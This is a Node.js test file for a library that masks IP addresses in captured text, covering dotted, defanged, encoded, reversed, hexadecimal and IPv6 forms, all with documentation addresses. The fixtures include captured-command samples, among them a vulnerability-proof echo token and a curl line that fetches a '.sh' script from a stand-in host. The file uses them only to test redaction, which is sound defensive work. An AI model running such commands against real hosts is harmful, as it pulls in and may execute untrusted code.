const { test, describe } = require('node:test');
const assert = require('node:assert/strict');
const { createMask } = require('../lib/address-mask');

// A documentation address (RFC 5737), like every address in these tests.
const mask = createMask(['203.0.113.77']);

describe('createMask', () => {
  test('the spelling found in captured commands', () => {
    assert.equal(
      mask('echo "===TOKEN_INI:VULN_PROOF_1775216954_203_0_113_77==="'),
      'echo "===TOKEN_INI:VULN_PROOF_1775216954_x_x_x_x==="'
    );
  });

  for (const [name, text, expected] of [
    ['dots', 'ping 203.0.113.77;', 'ping x.x.x.x;'],
    ['dashes', 'host-203-0-113-77.example.net', 'host-x-x-x-x.example.net'],
    ['defanged', '203[.]0[.]113[.]77', 'x[.]x[.]x[.]x'],
    ['one defanged dot', '203.0.113[.]77', 'x.x.x[.]x'],
    ['percent-encoded', 'u=203%2E0%2e113%2E77', 'u=x%2Ex%2ex%2Ex'],
    ['reversed, as in DNS', '77.113.0.203.in-addr.arpa', 'x.x.x.x.in-addr.arpa'],
    ['hexadecimal', '0xcb00714d', '0xcb00714d'.replace('cb00714d', 'x')],
    ['a provider line name', 'dsl-cb0071-77.example.net', 'dsl-x-x.example.net'],
  ]) {
    test(name, () => assert.equal(mask(text), expected));
  }

  test('other addresses stay', () => {
    for (const other of ['203.0.113.7', '203.0.113.770', '1203.0.113.77', '203.0.114.77']) {
      assert.equal(mask(other), other);
    }
  });

  test('a hash that contains the hexadecimal form stays', () => {
    const sha = `aa${'cb00714d'}${'0'.repeat(54)}`;
    assert.equal(mask(sha), sha);
  });

  test('finished JSON is still JSON', () => {
    const body = JSON.stringify({
      figures: [203, 0, 113, 77],
      strings: ['203', '0', '113', '77'],
      command: 'curl http://203.0.113.77/"a"\\.sh',
      total: 203,
    });
    assert.deepEqual(JSON.parse(mask(body)), {
      figures: [203, 0, 113, 77],
      strings: ['203', '0', '113', '77'],
      command: 'curl http://x.x.x.x/"a"\\.sh',
      total: 203,
    });
  });

  test('several addresses, IPv6 among them', () => {
    const both = createMask(['203.0.113.77', '198.51.100.9', '2001:db8::1']);
    assert.equal(both('203.0.113.77 198_51_100_9 [2001:DB8::1] 2001:db8::12'), 'x.x.x.x x_x_x_x [x:x::x] 2001:db8::12');
  });

  test('with nothing to mask, nothing changes', () => {
    assert.equal(createMask([])('203.0.113.77'), '203.0.113.77');
  });
});
